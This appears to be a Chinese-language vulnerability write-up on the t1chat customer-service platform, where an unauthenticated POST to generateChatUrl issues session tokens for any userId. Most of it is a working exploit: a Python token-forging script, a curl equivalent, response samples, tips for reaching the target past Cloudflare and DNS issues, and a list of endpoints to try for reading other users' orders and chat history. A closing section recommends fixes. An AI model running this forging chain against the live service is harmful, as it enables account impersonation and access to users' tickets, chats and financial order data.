# t1chat 客服中台 generateChatUrl 无鉴权签票 —— 任意 userId 客服会话 token 伪造

## 结论

客服中台（t1chat）的后台接口：

```
POST /admin-api/h5/oauth2/generateChatUrl
```

**对 POST 完全免鉴权**（同路径 GET 返回 401，说明安全规则只按 HTTP 方法放行）。
接口用租户**公开下发**的 `platform_public_key`（RSA-2048，PKCS#1 v1.5）解密请求体里的
`encryptedBody`，解出内层 `{"userId","spread","customer"}` 后，直接为该 `userId`
签发客服 H5 会话 token，返回：

```
https://chat.t1chat.com?token=<TOKEN>&language=en&type=0&platform_tag=<TAG>&userId=<N>&theme=null&showName=<NAME>
```

- 公钥来自客户端配置（由 App 账号 API 未授权下发），等于公开材料；
- 服务端不校验调用方会话、不校验 userId 是否存在/是否属于调用方；
- 换成不存在的号（如 `999999999999`）同样 `code 0` 签发 ⇒ 身份冒用 / 会话伪造。

> 同产品上游链路的取配置部分见知识库条目
> `nb9game-账号-api-api-clientversion-getclientconfig-未授权按-uid-读`
> （getClientConfig / loginGuest 等，body sign 为无密钥 md5）。
> 本条只讲 generateChatUrl 这一跳，两条可串成完整链。

## 前置条件

1. 目标 App 的账号 API `getClientConfig` 可未授权读取，拿到 `customer_ai_config`：
   - `appid`（16 位十六进制）
   - `spread`（数字串，如 85）
   - `platform_public_key`（约 398 字符 base64，解码后为 DER 的 RSA-2048 公钥）
   - `api_url`（即 `https://<租户 admin 域>/admin-api/h5/oauth2/generateChatUrl`）
2. 能访问该租户 admin 域（Cloudflare 前置时，本机 DNS 常为 fake-IP，必须禁用代理 + `--resolve` 真实 A）。
3. 本机 Python 带 `cryptography`（仅做 RSA PKCS#1 v1.5 加密，不需要私钥）。

## 复现

### 1. 构造加密体并签票

```python
# forge_chat_token.py  —— 无需任何账号，为指定 userId 签发客服会话 token
import base64, json, sys, urllib.request
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

ADMIN_HOST = "<租户 admin 域>"      # customer_ai_config.api_url 的 host
APP_ID     = "<APPID>"               # customer_ai_config.appid
SPREAD     = "<SPREAD>"              # customer_ai_config.spread
PUB_B64    = "<platform_public_key>" # base64(DER)，约 398 字符

def build_body(user_id, customer="https://<站点>/?sfid=1|0"):
    pub = serialization.load_der_public_key(base64.b64decode(PUB_B64))
    inner = json.dumps(
        {"userId": str(user_id), "spread": SPREAD, "customer": customer},
        separators=(",", ":"),          # 必须最紧凑，不要空格
    )
    encrypted = base64.b64encode(
        pub.encrypt(inner.encode(), padding.PKCS1v15())  # 不是 OAEP
    ).decode()
    return {"appId": APP_ID, "language": "en", "encryptedBody": encrypted}, len(inner)

if __name__ == "__main__":
    uid = sys.argv[1] if len(sys.argv) > 1 else "1"
    body, n = build_body(uid)
    print(f"[*] plaintext_len={n} payload_len={len(json.dumps(body))}", file=sys.stderr)
    req = urllib.request.Request(
        f"https://{ADMIN_HOST}/admin-api/h5/oauth2/generateChatUrl",
        data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"},
    )
    print(urllib.request.urlopen(req, timeout=20).read().decode())
```

自检：2048 位公钥 + 75 字节内层 JSON ⇒ 请求体约 412 字节。

等价的 curl（已把密文算好后）：

```bash
curl.exe --noproxy "*" -sS -i \
  --resolve <租户 admin 域>:443:<真实 A> \
  -H "Content-Type: application/json" \
  -X POST "https://<租户 admin 域>/admin-api/h5/oauth2/generateChatUrl" \
  --data '{"appId":"<APPID>","language":"en","encryptedBody":"<BASE64_RSA_BLOB>"}'
```

**不带** Cookie / Authorization / 签名头。

### 2. 命中响应

```http
HTTP/1.1 200 OK
Content-Type: application/json;charset=UTF-8
Server: cloudflare
CF-RAY: <...>

{"code":0,"data":"https://chat.t1chat.com?token=<TOKEN>&language=en&type=0&platform_tag=<TAG>&userId=1&theme=null&showName=<NAME>","msg":""}
```

改内层 `userId` 重发（间隔 ≥3s）：

```
userId=2            => {"code":0,"data":"...token=<TOKEN_B>...&userId=2"}
userId=999999999999 => {"code":0,"data":"...token=<TOKEN_C>...&userId=999999999999"}
```

不存在的号也签发 ⇒ 无存在性校验、无归属校验。

### 3. （报告记录的后续验证，本轮结构化证据未覆盖）

拿到 token 后直接当 Bearer 用：

```http
GET /app-api/system/person/redCount HTTP/1.1
Host: chat.t1chat.com
Authorization: Bearer <TOKEN>
```

报告中该请求返回 `{"code":0,"data":{"digitalWorkOrderCount":{...},"workOrderCount":{...}}}`，
即 token 被客服后端真实接受；`/app-api/system/uiconfig/get` 返回租户配置
（spreadId / domain / 客服头像路径）。**复用时必须自己确认这一步**，不要当成已证据。

## 判据（四组才算成立，缺一组都可能误判）

| # | 请求 | 观测 | 结论 |
|---|---|---|---|
| 1 | 无会话头 POST，encryptedBody 为合法密文，userId=1 | 200 + `code:0` + data 含 `token=` 与 `userId=1` | 免鉴权签票成立 |
| 2 | 同上去掉所有头、userId=2 / 999999999999 | 均 `code:0` 且 token 不同 | 无归属/存在性校验，可任意冒用 |
| 3 | POST 同 URL，body `{}` | `{"code":1002020000,"msg":"分盘配置不存在"}` | 排除"任何 POST 都返回 200"的泛回 |
| 4 | GET 同 URL | `{"code":401,"msg":"Account not logged in"}` | 只有 POST 免鉴权，鉴权逻辑存在但按方法漏放行 |
| 5 | 内层 userId 带 `'` / `&` | `{"code":1002020008,"msg":"认证授权失败"}` | 服务端确实解密并解析了内层，userId 参与校验 |

## 已还原的客服侧接口面（前端 bundle，供后续越权验证）

来源：`chat.t1chat.com/index-<hash>.js`（公开前端 bundle）。

- REST（`Authorization: Bearer <token>`）：
  `/app-api/system/person/{redCount,workorder,digitalWorkorder}`、
  `/app-api/system/chat/{pullHistoryMessage,queryOrder,queryOrderDetail,queryMultiOrder,addWorkOrder,readWorkOrder,checkImage,clickEvent}`、
  `/app-api/system/{uploadFile,submit/comment,uiconfig/get}`
- `queryMultiOrder?spreadName=&orderType=&language=&uid=<UID>`：**uid 由 query 参数传入**，
  具备按 uid 读他人订单（金额/银行卡/UTR）的 IDOR 面 —— **待验证**，不要直接当结论。
- `pullHistoryMessage` / `workorder` 对 GET 返回
  `{"code":405,"msg":"Request method is incorrect"}`，需 POST（`pageNo`/`pageSize`），
  聊天历史以 conversation JSON 返回。
- WebSocket：`wss://chat.t1chat.com/infra/ws?token=<token>&type=<type>&language=..&platform_tag=..&connect=N`
  —— token 走 URL 参数；`type` 若由客户端决定权限，存在垂直越权面，**待验证**。

## 失败时的常见原因

1. **403 / 526 / 超时**：本地 DNS 是 fake-IP（198.18.x.x），没加 `--resolve`，或代理又劫持回 fake-IP。
   先 DoH（1.1.1.1）取真实 A，再 `--noproxy "*" --resolve <host>:443:<A>`。
   部分出口 ASN（如部分 Cloudflare 段）会被目标 ASN 级 403 封死，换出口再试（本次测试租户即因此不可达，
   结论只在可达的租户实例上成立）。
2. **`code:1002020000 分盘配置不存在`**：`appId` 错/缺失，或该 appId 不属于这个租户域（每个租户独立分盘）。
3. **`code:1002020008 认证授权失败`**：服务端解不开 `encryptedBody`。逐项核对：
   - 是否把 **base16 的 platform_public_key base64 解码成 DER** 后 `load_der_public_key`（不是 PEM）；
   - padding 必须是 **PKCS1v15**，用 OAEP 会直接失败；
   - 内层 JSON 必须紧凑（`separators=(',',':')`），键名大小写 `userId/spread/customer` 不能错；
   - 加密后必须再 base64（标准，非 urlsafe）；
   - 不要混用 App 的其它公钥（客服平台公钥 ≠ App 网络加密公钥）。
4. **内层 userId 传数字还是字符串**：实测均用字符串 `"1"`；传含引号的 payload 会得到 1002020008，
   说明内层会被严格解析，不要指望注入。
5. **200 但 data 里没有 token**：多半打到了 GET 或错路径（大小写敏感），或命中了 WAF 的自定义回包；
   看 `CF-RAY` / `Server: cloudflare` 确认是不是应用层真实回包。

## 影响

- 任意 userId（含不存在用户）的客服会话伪造与账号面身份冒用；
- 若 token 被客服后端接受：具备读该用户工单、聊天历史、订单查询、上传附件的 API 权限；
- `queryMultiOrder` 的 `uid` 参数与 WS `type` 参数是水平/垂直越权的候选面（待验证）。

## 修复建议

- `generateChatUrl` 增加租户服务端签名/双向认证，禁止仅凭公开公钥签票；
- token 绑定真实账号会话，服务端校验 userId 归属与存在性；
- `/admin-api/**` 与 `/app-api/**` 统一鉴权，**不按 HTTP 方法放行**；
- `queryMultiOrder` 强制使用 token 内 uid，忽略客户端 uid；WS `type` 不得由客户端决定权限；
- token 限权、限时，聊天历史/订单接口做对象级授权。